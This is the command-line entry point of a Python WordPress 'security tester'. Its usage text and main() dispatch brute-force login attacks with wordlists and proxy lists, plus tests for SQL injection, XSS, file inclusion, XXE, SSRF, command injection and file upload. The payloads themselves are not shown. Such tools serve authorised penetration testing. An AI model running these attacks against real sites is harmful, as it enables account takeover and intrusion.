  python3 wp_security_tester.py --url https://example.com

{Fore.YELLOW}Advanced Options:{Style.RESET_ALL}
  --url URL              Target WordPress site URL (required)
  --proxy PROXY          Use proxy (e.g., http://127.0.0.1:8080)
  --userlist FILE        Custom username wordlist
  --passlist FILE        Custom password wordlist
  --proxylist FILE       Proxy list file
  --delay SECONDS        Delay between requests (default: 0.5)
  --workers NUM          Number of concurrent workers (default: 5)
  --full                 Run full comprehensive scan
  --brute                Run brute force attack only
  --vuln TYPE            Test specific vulnerability
  --help                 Show this help message

{Fore.YELLOW}Examples:{Style.RESET_ALL}
  python3 wp_security_tester.py --url https://example.com --full
  python3 wp_security_tester.py --url https://example.com --brute --userlist users.txt
  python3 wp_security_tester.py --url https://example.com --vuln sql
  python3 wp_security_tester.py --url https://example.com --proxy http://127.0.0.1:8080

{Fore.YELLOW}Interactive Mode:{Style.RESET_ALL}
  python3 wp_security_tester.py
    """)

def main():
    """Main entry point"""
    import argparse
    
    parser = argparse.ArgumentParser(description='WordPress Security Tester v3.0', add_help=False)
    parser.add_argument('--url', help='Target WordPress URL')
    parser.add_argument('--proxy', help='Proxy URL')
    parser.add_argument('--userlist', help='Username wordlist file')
    parser.add_argument('--passlist', help='Password wordlist file')
    parser.add_argument('--proxylist', help='Proxy list file')
    parser.add_argument('--delay', type=float, default=0.5, help='Delay between requests')
    parser.add_argument('--workers', type=int, default=5, help='Number of workers')
    parser.add_argument('--full', action='store_true', help='Run full scan')
    parser.add_argument('--brute', action='store_true', help='Run brute force only')
    parser.add_argument('--vuln', help='Test specific vulnerability')
    parser.add_argument('--help', action='store_true', help='Show help')
    
    try:
        args = parser.parse_args()
    except:
        print_usage()
        return
    
    if args.help or len(sys.argv) == 1:
        print_usage()
        
        if len(sys.argv) == 1:
            # Interactive mode
            print(f"\n{Fore.CYAN}Starting interactive mode...{Style.RESET_ALL}")
            url = input(f"{Fore.YELLOW}Enter WordPress site URL: {Style.RESET_ALL}").strip()
            if not url:
                print(f"{Fore.RED}[!] URL is required{Style.RESET_ALL}")
                return
            
            if not url.startswith(('http://', 'https://')):
                url = 'http://' + url
            
            proxy = input(f"{Fore.YELLOW}Proxy URL (optional, e.g., http://127.0.0.1:8080): {Style.RESET_ALL}").strip()
            proxies = {'http': proxy, 'https': proxy} if proxy else None
            
            tester = WordPressSecurityTester(base_url=url, proxies=proxies)
            tester.interactive_menu()
        return
    
    if not args.url:
        print(f"{Fore.RED}[!] URL is required. Use --url option.{Style.RESET_ALL}")
        print_usage()
        return
    
    # Configure tester
    proxies = None
    if args.proxy:
        proxies = {'http': args.proxy, 'https': args.proxy}
    
    tester = WordPressSecurityTester(
        base_url=args.url,
        proxies=proxies,
        delay=args.delay
    )
    
    # Load custom wordlists if provided
    if args.userlist:
        tester.load_wordlists(username_file=args.userlist)
    if args.passlist:
        tester.load_wordlists(password_file=args.passlist)
    if args.proxylist:
        tester.load_proxy_list(args.proxylist)
    
    # Run requested tests
    if args.full:
        tester.run_comprehensive_scan()
    elif args.brute:
        tester.brute_force_attack(max_workers=args.workers)
    elif args.vuln:
        vulnerability_tests = {
            'sql': tester.test_sql_injection,
            'xss': tester.test_xss_vulnerabilities,
            'lfi': tester.test_file_inclusion,
            'rfi': tester.test_file_inclusion,
            'xxe': tester.test_xxe,
            'ssrf': tester.test_ssrf,
            'command': tester.test_command_injection,
            'redirect': tester.test_open_redirect,
            'upload': tester.test_file_upload,
            'dir': tester.test_directory_listing
        }
        
        if args.vuln in vulnerability_tests:
            vulnerability_tests[args.vuln]()
        else:
            print(f"{Fore.RED}[!] Unknown vulnerability type: {args.vuln}{Style.RESET_ALL}")
            print(f"{Fore.YELLOW}Available types: {', '.join(vulnerability_tests.keys())}{Style.RESET_ALL}")
    else:
        # Default: interactive mode
        tester.interactive_menu()

if __name__ == "__main__":
    try:
        main()
    except KeyboardInterrupt:
        print(f"\n\n{Fore.YELLOW}[!] Scan interrupted by user{Style.RESET_ALL}")
        sys.exit(0)
    except Exception as e:
        print(f"\n{Fore.RED}[!] Fatal error: {str(e)}{Style.RESET_ALL}")
        import traceback
        traceback.print_exc()
        sys.exit(1)